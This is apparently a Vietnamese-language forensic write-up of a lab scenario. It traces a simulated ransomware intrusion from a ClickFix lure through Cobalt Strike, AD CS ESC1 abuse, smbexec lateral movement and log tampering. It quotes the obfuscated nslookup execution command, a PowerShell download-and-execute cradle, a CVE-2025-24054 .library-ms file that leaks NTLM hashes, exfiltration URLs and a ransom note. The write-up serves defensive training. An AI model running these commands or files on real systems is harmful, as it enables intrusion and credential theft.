# Maromafix Falldown - RansomHub

## Scenario

On the morning of March 22, 2026, Maromalix Corporation became the victim of a targeted ransomware attack.

Prior to the incident, the company's public-facing website was silently compromised by a threat actor. The attacker modified a single page on the site to display a convincing browser error message, instructing any visitor to run a short command on their machine to "fix" the issue — and one employee did exactly that.

**Investigation Scope**

Your task is to perform a comprehensive investigation to uncover the full extent of the breach and identify the tactics, techniques, and procedures (TTPs) used by the attacker. You are provided with the following resources:

- **Triage Images:** Disk triage images from four hosts — WKSTN-01, WKSTN-02, WKSTN-03, and DC01.
- **SIEM Logs:** An ELK instance with pre-parsed logs forwarded from all machines in the environment.
- **Network Diagram:** A diagram of the compromised environment is provided below for reference.

![image.png](image.png)

## Questions

### Initial Access

#### Q1: The attack chain begins with a single employee visiting the compromised company page (maromalix.cloud). Who was it, and when did that visit occur?

Chạy Hindsight để phân tích artifacts của browser:

```jsx
C:\Users\Administrator\Desktop\Start Here\Artifacts\WKSTN-01-C.65ffa1da1341bd73-F.D7050KS3FTJ3E.H\uploads\auto\C%3A\Users\omar.hassan\AppData\Local\Google\Chrome\User Data\Default

```

![image.png](image%201.png)

![image.png](image%202.png)

User `omar.hassan` đã truy cập page bị cho là đã bị compromised `maromalix.cloud` vào `2026-03-22 14:28:32`  trên máy `WKSTN-01`

#### Q2: Visiting the compromised page led to a command being executed on the victim's machine that kicked off the entire attack chain. What is that command? (Avoid format issue and get the exact answer from registry, Exclude the & operator and comment that follows it)

Tìm id 1 Process Creation sau mốc thời gian tìm được ở câu 1:

```jsx
event.code :1  and @timestamp > "2026-03-22T14:28:32.000" and agent.name: WKSTN-01
```

![image.png](image%203.png)

```jsx
"C:\Windows\system32\cmd.exe"" /c ""for /f ""tokens=1*"" %%i in ('n^s^^l^^o^o^kup -timeout^=5 example.com  3.77.33.191 ^| findstr Name:') do %%j"" & :: Set back and stay still and fixes will be applied now"
```

Sau khi lọc các kí tự làm rối thì ta được:

```jsx
for /f "tokens=1*" %%i in ('nslookup -timeout=5 example.com 3.77.33.191 | findstr Name:') do %%j
```

Đầu tiên là gửi DNS Query đến `3.77.33.191` - có thể là C2 Server của Attacker, sau đó `findstr` lọc những dòng có `Name:` trong output sau đó là `do %%j` - Thực hiện phần nội dung sau `Name:` Ngoài ra còn message: `Set back and stay still and fixes will be applied now` , có thể là decoy cho 1 kĩ thuật phishing nào đó.

<aside>
🔗

`nslookup → findstr Name: → for /f → command execution`

</aside>

Một điểm rất đáng chú ý là process này có parent là `Explorer.exe` , kết hợp cùng với thời gian ghi lại process này chỉ cách khoảng 10 giây từ lúc user truy cập vào page bị compromised;

rất có thể người dùng này bị dính bẫy clickfix - một kĩ thuật tấn công mạng dạngsocial engineering, trong đó kẻ xấu gài sẵn mã độc vào clipboard và lừa người dùng tự copy – paste lệnh vào hệ thống để cài mã độc.

Ta có thể tìm `RunMRU (Run Most Recently Used)`  để xác định giả thuyết - một Registry key của Windows dùng để lưu lịch sử những lệnh hoặc đường dẫn mà người dùng đã nhập thông qua hộp thoại Run (Win + R).

```jsx
rip.exe -r .\NTUSER.DAT -p runmru 
```

![image.png](image%204.png)

Vậy user `omar.hassan` đã thực sự thực thi lệnh này, củng cố giả định mắc bẫy click-fix của ta vừa rồi.

#### Q3: What is the IP address of the attacker-controlled DNS server, and in which field of the response was the payload returned?

→ `3.77.33.191, Name`

### Execution

#### Q4: Following the execution chain from the DNS response, what is the next-stage payload that was executed on the victim machine?

Để điều tra 1 execution chain, cách dễ nhất là lồng liên tục ProcessGUID và ParentProcessGUID:

```jsx
event.code :1  and @timestamp > "2026-03-22T14:28:32.000" and agent.name: "WKSTN-01" and winlog.event_data.ParentProcessGuid : ("{97C502F8-FC9C-69BF-3F19-000000009A03}" or "{97C502F8-FC9C-69BF-4419-000000009A03}")

```

![image.png](image%205.png)

![image.png](image%206.png)

![image.png](image%207.png)

Sau khi lệnh ban đầu được thực thi, Attacker bắt đầu tải script bằng `powershell -nop -w hidden -c IEX((new-object net.webclient).downloadstring('http://35.158.162.78/a'))` , ghi lệnh vào registry để đảm bảo persitence - mỗi khi `omar.hassan` đăng nhập thì mã độc sẽ lại được tải về máy.

Kế tiếp đó là các lệnh discovery, đáng chú ý là attacker cũng kiểm tra xem môi trường có `.Net Framework` hay không.

Có một vài process khả nghi sử dụng `QA.exe` `cmd.exe /C .\QA.exe --collectionmethods All --outputdirectroy C:\Users\omar.hassan\Q2_review --zipfilename` , thử điều tra thêm về image này:

```jsx
event.code :1  and @timestamp > "2026-03-22T14:28:32.000" and agent.name: "WKSTN-01" and winlog.event_data.Image : QA.exe
```

![image.png](image%208.png)

Image này có OriginalFileName là `SharpHound.exe` 

![image.png](image%209.png)

Đây là 1 tool phục vụ cho AD Discovery.

Có thêm 2 tool cũng được dùng:

| Công cụ | Hoạt động |
| --- | --- |
| Certutil | Enumerate certificate templates được publish trong AD |
| Certify | Tìm kiếm các cấu hình AD CS có khả năng bị khai thác |

Đây là dấu hiệu attacker đang tìm kiếm cơ hội privilege escalation thông qua Active Directory Certificate Services. Đặc biệt, `Certify.exe find /vulnerable` rất đáng chú ý vì nó trực tiếp tìm các certificate template misconfiguration.

Cuối cùng là dùng lệnh copy `2026_Payroll_Adjustments.zip` - có thể là một file chứa mã độc đến các network shares của `DC01` .

#### Q5: The downloaded payload was captured across multiple script block log entries. Reconstruct the full script, then decode each layer until you extract the final PE file — what C2 framework does this beacon belong to?

![image.png](image%2010.png)

Các process của powershell có PID là 3132, ta có thể pivot PID này sang event 4104 để tìm script block logging:

```jsx
event.code: 4104 and winlog.process.pid :3132
```

![image.png](image%2011.png)

Nhìn theo timestamp, ta cần lựa chọn đúng script block đầu tiên `winlog.event_data.ScriptBlockId:04a95dc5-272c-495d-8174-37cfa5cc9ab7` để điều tra thêm.

![image.png](image%2012.png)

Có vẻ được mã hóa chủ yếu bằng base64, ta sẽ giải mã toàn bộ block này.

![image.png](image%2013.png)

![image.png](image%2014.png)

Bên trong còn payload khác được mã hóa base64 rồi sau đó xor với key=35

![image.png](image%2015.png)

Decode xong ta tìm được DOS Header → đây là một file PE. Giờ export thành file để lấy hash.

![image.png](image%2016.png)

![image.png](image%2017.png)

Đây là một beacon thuộc họ `Cobalt Strike`.

#### Q6: Extract the beacon's configuration. What User-Agent is this beacon configured to use in its HTTP requests?

![image.png](image%2018.png)

Lab đã cung cấp sẵn `1768.py` , một tool để giải mã Cobalt Strike beacons.

![image.png](image%2019.png)

![image.png](image%2020.png)

- `payload type`: `windows-beacon_https-reverse_https` — Beacon giao tiếp thông qua HTTPS, khiến lưu lượng mạng của nó khó bị phân biệt với hoạt động duyệt web thông thường hơn.
- `port`: `443` — tiếp tục sử dụng cổng HTTPS tiêu chuẩn, giúp lưu lượng C2 dễ hòa lẫn với traffic hợp pháp.
- `sleeptime`: `5000` — Beacon thực hiện check-in (liên lạc với máy chủ C2 để kiểm tra nhiệm vụ mới) mỗi 5 giây.
- `server, get-uri`: `63.177.81.212,/updates` — đây là địa chỉ máy chủ C2 và URI mà Beacon sử dụng để nhận các tác vụ từ attacker.
- `post-uri`: `/submit` — URI được sử dụng để gửi kết quả thực thi tác vụ trở lại cho attacker.
- `spawnto_x86 / spawnto_x64`: `rundll32.exe` — các tác vụ hậu khai thác (post-exploitation) được inject vào process này nhằm che giấu hoạt động độc hại dưới một tiến trình Windows hợp pháp.
- `license-id`: `987654321` — một giá trị khác với mặc định, có thể cho thấy phiên bản Cobalt Strike đã bị chỉnh sửa hoặc sử dụng trái phép.
- `useragent`: Chuỗi User-Agent đầy đủ của trình duyệt được cấu hình bên dưới.
- `http_get_header`: Metadata được mã hóa Base64, thêm tiền tố `user=` và gửi trong HTTP `Cookie` header. Đây là một kỹ thuật né tránh phát hiện thường thấy trong cấu hình **Malleable C2**.

→ `0x0009 useragent  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'`

### Persistence

#### Q7: At what timestamp did the persistence mechanism get established?

Ta đã tìm được thông tin ở chuỗi thực thi tìm được:

```jsx
event.code :1  and @timestamp > "2026-03-22T14:28:32.000" and agent.name: "WKSTN-01" 
and winlog.event_data.ParentProcessGuid : ("{97C502F8-FC9C-69BF-3F19-000000009A03}" or "{97C502F8-FC9C-69BF-4419-000000009A03}")

```

![image.png](image%2021.png)

Attacker còn thêm cả lệnh download script vào Registry `\CurrentVersion\Run` với giá trị `Update` để đảm bảo mỗi khi user đăng nhập vào máy, script (chính là beacon cobalt strike vừa tìm được) sẽ được tải về và tự thực thi.

→ `2026-03-22 18:49`

#### Q8: What is the full path of the directory the attacker used to store their tools and collected output?

![image.png](image%2022.png)

Các tool và dump output được chứa trong `C:\Users\omar.hassan\Q2_review`

#### Q9: The attacker used a recon tool to map the domain, but renamed it to avoid detection based on its filename. What is the original name of this tool executable, and what name was it given on disk?

Ta đã điều tra trước đó:

Có một vài process khả nghi sử dụng `QA.exe` `cmd.exe /C .\QA.exe --collectionmethods All --outputdirectroy C:\Users\omar.hassan\Q2_review --zipfilename` , thử điều tra thêm về image này:

```jsx
event.code :1  and @timestamp > "2026-03-22T14:28:32.000" and agent.name: "WKSTN-01" and winlog.event_data.Image : QA.exe
```

![image.png](image%208.png)

Image này có OriginalFileName là `SharpHound.exe` 

![image.png](image%209.png)

Đây là 1 tool phục vụ cho AD Discovery.

→ `Sharphound.exe, QA.exe`

#### Q10: What is the name of the final output archive written to disk by the recon tool?

Ta đã biết hành động recon được thực hiện trên máy `WKSTN-01` với user là `omar.hassan` , giờ chuyển sang parse MFT và USN journal bằng `MFTEcmd` .

```jsx
MFTECmd.exe -f '.\$MFT' --csv . --csvf mft.csv
MFTECmd.exe -f '.\$Extend\$UsnJrnl%3A$J' -m '.\$MFT' --csv . --csvf journal.csv
```

![image.png](image%2023.png)

Dùng `TimelineExplorer` để đọc file csv:

![image.png](image%2024.png)

Tuy nhiên tra trong MFT không tìm được gì, có thể tên folder đã bị thay đổi, chuyển qua USN Journal cho biết những thay đổi nào đã xảy ra với file và thư mục.

Filter `Contains([Parent Path], 'Q2') And Contains([Update Reasons], 'FileCreate')` giúp ta lọc những file được tạo trong thư mục này:

Theo dõi theo thời gian Sharphound được dùng: `18:52:46` , ta tìm được đáp án mình cần:

![image.png](image%2025.png)

→ `20260322185250_revenue.zip` 

#### Q11: The attacker used a Windows utility to enumerate all certificate templates published in the Active Directory. What is the name of this utility, and what is the name of the output file?

![image.png](image%2026.png)

Đây là command attacker sử dụng Certutil để enumerate các Certificate Templates được publish trong Active Directory, sau đó lưu kết quả vào file `template_audit.log`.

Đây là hoạt động Active Directory Certificate Services (AD CS) Discovery, thường được thực hiện để tìm kiếm certificate template misconfiguration có thể dẫn đến privilege escalation.

→ `certutil, template_audit.log`

### Credential Access

#### Q12: The attacker moved a file onto shares hosted on the Domain Controller. What was the name of the file copied to the shares, and which shares did the attacker successfully write it to? (List the shares in the order the file was written to them.)

![image.png](image%2027.png)

Tìm id 11 File Creation thì không thấy event nào, thử chuyển sang dò Windows Event 4689 để biết process `cmd.exe` tương ứng có thành công hay không.

![image.png](image%2028.png)

Mấu chốt là đọc được field `ExitStatus` , nếu giá trị là `0x0` thì tiến trình đã kết thúc thành công.

```jsx
process.pid: ("2596" or "7056" or "1592" or "8068") 
or winlog.event_data.processId : ("2596" or "7056" or "1592" or "8068") 
and event.code: (4689 or 1) and *cmd.exe*
```

![image.png](image%2029.png)

![image.png](image%2030.png)

![image.png](image%2031.png)

![image.png](image%2032.png)

Vậy `2026_Payroll_Adjustments.zip` được ghi thành công vào `\Finance` và `\IT-Helpdesk` 

Nếu làm theo cách đơn giản hơn thì ta chỉ cần tra MFT và USN Journal của DC01:

```jsx
MFTECmd.exe -f '.\$MFT' --csv . --csvf mft.csv
MFTECmd.exe -f '.\$Extend\$UsnJrnl%3A$J' -m '.\$MFT' --csv . --csvf journal.csv
```

![image.png](image%2033.png)

#### Q13: That file was actually a ZIP archive. What is the name of the file contained inside it?

![image.png](image%2034.png)

File .zip sau đó đã bị xóa, tuy nhiên khi truy vết trong USN thì ta có thể tìm được file được extract: `2026_Payroll_Adjustments.library-ms`

#### Q14: The inner file was subsequently deleted, but we were able to recover it through filesystem forensics. Examining its content reveals a UNC path pointing to an attacker-controlled server. Given this file extension and UNC path, and knowing the attacker's intention was to steal users' NTLM hashes — what CVE does this file exploit?

![image.png](image%2035.png)

## **CVE-2025-24054**

Microsoft, on March 11, 2025, released a security patch protecting against a vulnerability in Windows Explorer that leaks **NTLMV2-SSp** when a malicious `.library-ms` file is extracted from a `ZIP archive.` This vulnerability was classified with the CVE ID, **CVE-2025-24054** and was exploited in all the latest Windows versions. This vulnerability is triggered when a user extracts a ZIP archive containing a malicious `.library-ms` file. This event will trigger Windows Explorer to initiate an SMB authentication request to a remote server and, as a result, it leaks the user’s NTLM hash without any user interaction.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="<http://schemas.microsoft.com/windows/2009/library>">
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\\\ATTACKER_IP\\SHARE_NAME</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

The images below demonstrate network activity where a user’s **NTLMV2-SSp hash** is leaked via SMB to a malicious SMB server at IP address `194.127.179[.]157`. Once the user triggers the exploit with minimal interaction, the client initiates SMB requests. Upon processing the `NTLMSSP_AUTH` message, the client inadvertently leaks the user’s NTLMV2-SSp to the malicious server.

Figure 1 — CVE-2025-24054, Exploit PCAP.

![Figure 1 — CVE-2025-24054, Exploit PCAP.](https://research.checkpoint.com/wp-content/uploads/2025/04/img_pcapv2-1024x129.png)

Figure 1 — CVE-2025-24054, Exploit PCAP.

Figure 2 — PCAP NTLMv2-SSP Hash.

![Figure 2 — PCAP NTLMv2-SSP Hash.](https://research.checkpoint.com/wp-content/uploads/2025/04/img_pcapv21-Copy.png)

Figure 2 — PCAP NTLMv2-SSP Hash.

Exposing a user’s NTLMV2-SSp hash allows the attacker to obtain the user’s password by brute force or perform relay attacks. If the compromised account has high privileges and improper mitigations (such as SMB signing and NTLM relay protections), this could lead to lateral movement, privilege escalation, or even full domain compromise.

Microsoft had initially assigned the vulnerability the CVE identifier **`CVE-2025-24071`**, but it has since been updated to **`CVE-2025-24054`**.

#### Q15: We believe any interaction with this file was enough to trigger the CVE. Which users were affected? (listed in the order they interacted with the file)

Kiểm tra 5140 và 5145:

![image.png](image%2036.png)

3 user lần lượt bị nhiễm là `nour.khalil`, `omar.hassan`, `ahmed.farouk`

#### Q16: Exploiting the CVE above gave the attacker access to the NTLM hashes of those users, and potentially their plaintext passwords. The last user to access the file was a member of a group with certificate enrollment rights. We suspect the attacker used these recovered credentials to request a certificate and impersonate a more privileged account. What is the UPN specified in the Subject Alternative Name (SAN) field of that certificate request?

Event ID 4886: Certificate Services received a certificate request.

![image.png](image%2037.png)

Có thể thấy `khaled.ibrahim` là requester nhưng cert lại đại diện `mohamed.elfeky` 

Vậy `khaled.ibrahim`  đã thành công giả danh `mohamed.elfeky` , thông tin này sẽ càng nguy hiểm hơn nếu `mohamed.elfeky` là tài khoản có quyền cao trong domain.

#### Q17: What is the name of the vulnerable certificate template, and what ESC category does it fall under?

```jsx
Certificate Services received a certificate request. 
Request ID: 4 Requester: MAROMALIX\khaled.ibrahim 
Attributes: CertificateTemplate:Maromalix-UserAuth 
SAN:upn=mohamed.elfeky@maromalix.corp
```

![image.png](image%2038.png)

Để ý `Certify.exe` , đây là một tool ta đã phát hiện beacon sử dụng kèm theo `certutil.exe` 

![image.png](image%2039.png)

![image.png](image%2040.png)

Câu lệnh hoàn toàn trùng khớp, ở đây attacker đã dùng `Certify.exe` để tìm vulnerable templates trong AD.

→ `Maromalix-UserAuth, ESC1`

#### Q18: At what timestamp did the attacker first authenticate as the impersonated account using the certificate?

Ta cần tìm Windows Security Event ID 4768 - sự kiện yêu cầu Kerberos Ticket Granting Ticket (TGT).

![image.png](image%2041.png)

Ngoài các PreAuthType=2 - Xác thực Kerberos thông thường bằng password thì còn bắt gặp PreAuthType=16 PA-PK-AS-REQ, certificate-based authentication (PKINIT).. Thời gian cũng đúng timestamp xác thực TGT ta vừa tìm được ở trên.

### Lateral Movement

#### Q19: Using the newly compromised account, the attacker authenticated to four machines almost simultaneously. Provide all four Logon IDs from these authentication events, listed in the order they occurred.

Lọc 4624 sau timestamp vừa rồi với `TargetUserName:mohamed.elfeky` sau đó lấy LogonID từ các sự kiện ghi lại đăng nhập liên tục vào các máy khác nhau.

![image.png](image%2042.png)

![image.png](image%2043.png)

→ `0x31e05ca, 0x26329b2, 0x102c1cc0, 0x39ffeda`

#### Q20: Across those four sessions, the attacker executed commands remotely by repeatedly creating and deleting a short-lived service with a very distinctive command-line pattern. Based on that pattern, what tool was used?

Để tìm service vừa được tạo thì tìm 4697, 7045. Ta sẽ dùng các LogonID vừa tìm được để lấy đúng session mà attacker đã đăng nhập vào máy.

```jsx
(0x31e05ca or 0x26329b2 or 0x102c1cc0 or 0x39ffeda) and event.code: (7045 or 4697)
```

![image.png](image%2044.png)

Các lệnh có cấu trúc rất giống nhau, thử research xem sao:

![image.png](image%2045.png)

- Tạo một service Windows tạm thời trên máy từ xa.
- ImagePath của service thực thi lệnh của kẻ tấn công thông qua %COMSPEC%, ghi đầu ra vào một network share, sau đó xóa tệp batch.
- Service sẽ bị xóa ngay sau khi chạy.

![image.png](image%2046.png)

→ `SMBEXEC.PY` 

#### Q21: Search the SigmaHQ repository on GitHub — which detection rule detects this tool's activity?

![image.png](image%2047.png)

![image.png](image%2048.png)

→ `win_system_hack_smbexec`

#### Q22: To prevent the SIEM from receiving further logs, the attacker began stopping log shipping services across all hosts. At what timestamp was the first service stopped?

Quan sát thêm một chút ta có thể thấy attacker đang dùng `sc` (viết tắt của Service Control, tệp thực thi là `sc.exe`) , công cụ dòng lệnh tích hợp sẵn trên Windows dùng để giao tiếp với Service Control Manager (SCM) để tắt service trên các máy, cụ thể ở đây là `filebeat`.

![image.png](image%2049.png)

Lệnh `sc stop filebeat` gửi tín hiệu dừng dịch vụ thu thập log **`filebeat`** của hệ thống [**Elastic Beats**](https://www.elastic.co/docs/reference/beats/filebeat/shutdown) trên Windows. Khi dịch vụ này dừng, máy trạm hoặc máy chủ sẽ ngừng gửi nhật ký hệ thống (logs) về máy chủ giám sát tập trung - Elastic, chính là SIEM ta đang dùng trong lab.

Nhưng để lấy đúng timestamp service đầu tiên bị tắt, ta sẽ tìm ID 1 có process dùng `sc`

Ngoài lệnh dừng filebeat ra ta còn thấy các lệnh gọi đến script của attacker qua kĩ thuật dùng `smbexec.py` đã được execute thành công.

![image.png](image%2050.png)

→ `2026-03-22 19:52`

#### Q23: What service did the attacker stop that caused a complete gap in logs reaching the SIEM?

Ta biết vào attacker đã dừng service filebeat vào `19:52` , sau đó đến `20:03` thì thấy lệnh bật các service khác bao gồm `filebeat` và đáng chú ý là `winlogbeat` - service ship logs của Windows, vậy giả thuyết hợp lí nhất là attacker đã dừng chính service của `winlogbeat` làm bị miss 10 phút ghi logs.

![image.png](image%2051.png)

#### Q24: Before restarting the shipping services, the attacker cleared the Windows event logs to destroy evidence of what happened during the blind window. At what timestamp was the first log cleared?

Ta có thể thử kiểm tra Event ID 1102 trong security logs của Windows cảnh báo rằng nhật ký kiểm tra bảo mật (Audit Log) đã bị xóa.

![image.png](image%2052.png)

Thời gian logs bị xóa là vào `20:02` , có một công cụ đặc trưng của Windows thường được kẻ xấu dùng để xóa logs là `wevtutil` với lệnh thường gặp là `wevtutil cl Security` hoặc `wevtutil.exe clear-log System` , thử tìm xem có process nào dùng hay không:

![image.png](image%2053.png)

Vậy là đã rõ, attacker đã dùng `wevtutil` để xóa logs của Sysmon và Windows Security vào thời gian trên.

### Q25: How many minutes elapsed between the log shippers being stopped and them being restarted?

→ Từ 19:52 đến 20:03 là khoảng 11 phút.

### Impact

#### Q26: During the logging gap, the attacker deployed ransomware across the targeted machines using the same method and the same binary path on each host. What is the full path of the ransomware binary dropped?

Tuy không thể điều tra trên SIEM vì logging gap, ta có thể chuyển sang điều tra MFT và USN Journal từ artifact:

![image.png](image%2054.png)

Có một file tên `Missme.exe` được tạo trong `.\Windows\Temp` 

#### Q27: What file extension was appended to the encrypted files?

Lướt xuống một chút thì ta tìm được file có extension lạ là `.94ccaa` , rất nhiều khả năng đây là file bị mã hóa bởi ransomware vừa tìm được ở câu trước.

![image.png](image%2055.png)

![image.png](image%2056.png)

Đã rõ, hàng loạt file đã bị mã hóa vào `20:00` , chỉ ngay sau khi ransomware vừa được deploy.

#### Q28: How many files were encrypted on WKSTN-01?

![image.png](image%2057.png)

→ `40` files đã bị mã hóa trên WKSTN-01.

#### Q29: On which machine did the ransomware deployment fail?

Ta sẽ parse USN của tất cả 4 máy có artifacts trong lab:

```jsx
MFTECmd.exe -f '.\$Extend\$UsnJrnl%3A$J' -m '.\$MFT' --csv . --csvf journal.csv
```

![image.png](image%2058.png)

Trên máy WKSTN-03 có ghi lại file `Missme.exe` đã được tạo nhưng không tìm được file nào có extension `.94ccaa` sau đó, nhiều khả năng là file đã bị chặn hoặc xóa bởi Windows Defender.

#### Q30: Windows Defender detected the ransomware on that machine and took action. What threat label did Defender assign to the binary, and what action did it take?

Tìm Event ID 1117 (Windows Defender antivirus action taken) trên WKSTN01:

![image.png](image%2059.png)

![image.png](image%2060.png)

Ngoài cách ly file `Missme.exe` , ta cũng thấy Windows Defender cũng thành công trong việc xóa script cài đặt beacon Cobalt Strike trước khi nó kịp thực thi.

#### Q31: Using `defender-dump.py` script recover and start your static analysis on the ransomware binary. The ransomware attempts to hide its tracks, remove evidence of its execution, and delete itself. What is the hardcoded command it uses to do this?

`defender-dump.py` được lab cung cấp để recover lại ransom `Missme.exe` bị xóa để phân tích.

![image.png](image%2061.png)

![image.png](image%2062.png)

![image.png](image%2063.png)

Đây là file 32-bit .NET, ta có thể dùng DnSpy để phân tích.

![image.png](image%2064.png)

`ping -n 10` tạo khoảng chờ xấp xỉ 9 giây (tùy thời gian phản hồi), đủ để tiến trình ransomware kết thúc và giải phóng file handle. Sau đó hai thao tác xóa được thực hiện.

#### Q32: The ransomware implements a double extortion strategy — it stages and exfiltrates copies of victim files before encrypting them. What is the full URL the ransomware uploads the staged data to?

![image.png](image%2065.png)

→ [`http://35.158.162.78:8080/upload`](http://35.158.162.78:8080/upload)

#### Q33: What is the .onion address found in the ransom note where victims are directed to negotiate?

![image.png](image%2066.png)

```jsx
What happened?
Your network has been breached and all data encrypted.
We have also downloaded a significant amount of sensitive data prior to encryption, including:
- Financial records and reports 
- Employee and HR data
- Client and customer information  
- Internal communications and documents
How to recover your data?
We are the only ones who can decrypt your files.
Third-party tools will not work and will permanently corrupt your data.
Steps to restore:
1. Download and install TOR Browser:  https://www.torproject.org/download/
2. Visit our negotiation portal: http://ransomhubn3snwif3ixzs7hdpsnpfiqzqyqbgzgkiodglqwrj7jk5cqd.onion  
3. Enter your client ID to open a session:     --> ",victimId,
How much time do you have?
You have 90 hours.
After this deadline your data will be published on our blog and offered for sale.
WARNING:
- Do NOT rename or modify encrypted files (.",Program.FileExt, extension)
- Do NOT use third-party decryption software
- Do NOT contact law enforcement or data recovery firms
- Do NOT restart or shut down affected systems
Contacting law enforcement will not help recover your data and will only result in immediate publication.
```

→ `http://ransomhubn3snwif3ixzs7hdpsnpfiqzqyqbgzgkiodglqwrj7jk5cqd.onion`

### Recovery

#### Q34: Trace back to the user at the origin of the attack chain. One of their encrypted files is named Today task.txt. Dump it from mft, decrypt it now you have obtained the key,IV from decompiled ransom and provide its content.

Nạn nhân đầu tiên là `omar.hassan` trên máy `WKSTN-01`

![image.png](image%2067.png)

```jsx
 MFTECmd.exe -f '.\$MFT' --csv . --de 359005
```

![image.png](image%2068.png)

![image.png](image%2069.png)

Từ `EncryptBytes()`:

```
aes.Key = Program.AesKey;
aes.IV = Program.AesIV;
aes.Mode = CipherMode.CBC;
aes.Padding = PaddingMode.PKCS7;
```

**Chuyển Key và IV sang Hex:** 

AES Key (32 bytes)

![image.png](image%2070.png)

![image.png](image%2071.png)

```
3F8A2C1D7B4E9F6A0C5D2E8B1F3A7C4E
D1A3F50B6C9E2D4F8A1B7C3E5D9F2A6B
```

AES IV (16 bytes)

![image.png](image%2072.png)

```
9B4F2A7C1E3D8F5BA26E0CD43F7A1B8E
```

![image.png](image%2073.png)

**AES Decrypt:**

Lấy toàn bộ dữ liệu từ trường `Resident Data`:

```
54C8D6077698505AAE3D6D6329DAF25B
98A6691A3CD158AA0B637EE7D9BED658
F819A1F14FECACD39C89B2FCB7B6E0DE
81DCFCC728EDC1911614A000924F2884
C0699E2691BC5D52DA09672C054E8596
```

![image.png](image%2074.png)

→ `Review Q1 actuals, reconcile accounts, and forecast Q2 financials`

## Tổng quan Timeline

| Thời gian | Giai đoạn | Diễn biến |
| --- | --- | --- |
| **Trước 2026-03-22** | Initial Access preparation | Attacker âm thầm compromise website công ty `maromalix.cloud` và sửa một trang để hiển thị thông báo lỗi giả, hướng dẫn khách truy cập chạy một command để “khắc phục” sự cố. |
| **2026-03-22 14:28:32** | Initial Access | Nhân viên `omar.hassan` truy cập trang web đã bị compromise trên máy `WKSTN-01`. |
| **14:28:44** | Execution — ClickFix | Omar làm theo hướng dẫn giả và chạy command qua hộp thoại Run (Win+R). Command dùng `nslookup` truy vấn DNS server do attacker kiểm soát (`3.77.33.191`), lọc dòng `Name:` rồi thực thi nội dung nhận được. |
| **14:28:44** | Execution — PowerShell stager | Nội dung DNS dẫn tới PowerShell download cradle. PowerShell chạy ẩn, tải script từ `http://35.158.162.78/a` bằng `DownloadString()` và thực thi bằng `IEX`. |
| **Sau khi stager chạy** | C2 establishment | Script nhiều lớp được giải mã và cuối cùng nạp Cobalt Strike Beacon. Beacon được cấu hình giao tiếp HTTPS tới `63.177.81.212:443`, sử dụng URI `/updates` để nhận tác vụ và `/submit` để gửi kết quả. |
| **2026-03-22 18:49:48** | Persistence | Attacker tạo giá trị `Update` trong `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`. Giá trị này chạy lại PowerShell download cradle khi `omar.hassan` đăng nhập. |
| **18:49:59–18:50:07** | Discovery | Attacker kiểm tra các phiên bản .NET Framework được cài trên máy, nhằm nắm thông tin môi trường trước khi sử dụng các công cụ tiếp theo (Ransomware). |
| **18:52:31–18:52:38** | Active Directory discovery | Attacker chạy công cụ SharpHound đã đổi tên thành `QA.exe` hai lần nhưng dùng sai tham số `--outputdirectroy`, khiến các lần chạy này không tạo được output như mong muốn. |
| **18:52:46** | Active Directory discovery | Attacker chạy lại `QA.exe` với tham số đúng `--outputdirectory`, thu thập thông tin Active Directory và lưu kết quả trong `C:\Users\omar.hassan\Q2_review`. |
| **18:53:34** | Collection | Archive kết quả SharpHound được tạo với tên `20260322185250_revenue.zip`. |
| **19:17:53** | AD CS discovery | Attacker chạy `certutil -v -template` và lưu thông tin các certificate template vào `Q2_review\template_audit.log`. |
| **19:18:39** | AD CS discovery | Attacker chạy `Certify.exe find /vulnerable` để tìm các certificate template có cấu hình có thể bị khai thác. |
| **19:19:22–19:19:38** | Network / domain discovery | Attacker phân giải tên `DC01`, truy vấn NetBIOS và liệt kê các network share trên Domain Controller bằng `nslookup`, `nbtstat` và `net view`. |
| **19:20:12–19:20:31** | Credential access preparation | Attacker thử copy `2026_Payroll_Adjustments.zip` vào bốn share trên `DC01`: `Development`, `Finance`, `HR` và `IT-Helpdesk`. Hai lần copy vào `Finance` và `IT-Helpdesk` thành công; `Development` và `HR` thất bại. |
| **Sau khi ZIP được phân phối** | Credential Access | Archive chứa file `2026_Payroll_Adjustments.library-ms`. File XML này tham chiếu tới một SMB UNC path do attacker kiểm soát. Khi người dùng truy cập file/thư mục theo điều kiện khai thác của lỗ hổng, máy nạn nhân phát sinh SMB authentication và làm lộ NetNTLMv2 challenge-response. |
| **Sau khi file được phân phối** | Credential Access | Ba người dùng bị ảnh hưởng theo thứ tự tương tác được xác định trong lab: `nour.khalil`, `omar.hassan`, sau đó `ahmed.farouk`. Attacker nhắm tới thông tin xác thực của người dùng có quyền enrollment certificate. |
| **2026-03-22 19:46:21** | Privilege Escalation — AD CS | Một certificate request được gửi với requester `MAROMALIX\\khaled.ibrahim`, sử dụng template `Maromalix-UserAuth` và chỉ định SAN UPN của tài khoản khác: `mohamed.elfeky@maromalix.corp`. Đây là hành vi impersonation thông qua certificate template dễ bị khai thác (ESC1). |
| **19:46:22** | Privilege Escalation — AD CS | Certificate request nói trên được CA cấp. |
| **19:47:17** | Credential Access / Privilege Escalation | Attacker sử dụng certificate để thực hiện Kerberos PKINIT và yêu cầu TGT cho tài khoản `mohamed.elfeky`, qua đó xác thực dưới danh tính được impersonate. |
| **19:50:59** | Lateral Movement | Tài khoản `mohamed.elfeky` được sử dụng để đăng nhập gần như đồng thời vào `WKSTN-01`, `WKSTN-02`, `WKSTN-03` và `DC01`. |
| **Sau các lần đăng nhập trên** | Lateral Movement | Attacker sử dụng Impacket `smbexec.py` để thực thi lệnh từ xa. Công cụ tạo các Windows service tạm thời, chạy command thông qua `%COMSPEC%`, chuyển output qua SMB share rồi xóa batch file và service. |
| **Từ 19:51:59** | Defense Evasion | Attacker bắt đầu dừng các dịch vụ log shipping trên các máy. `Filebeat` là dịch vụ đầu tiên được dừng; sau đó `Winlogbeat` cũng bị dừng, làm gián đoạn việc chuyển Windows Event Logs về SIEM. |
| **Trong khoảng blind window** | Impact preparation | Trong thời gian telemetry bị gián đoạn, attacker triển khai ransomware binary `Missme.exe` tại `C:\Windows\Temp\` trên các máy mục tiêu. |
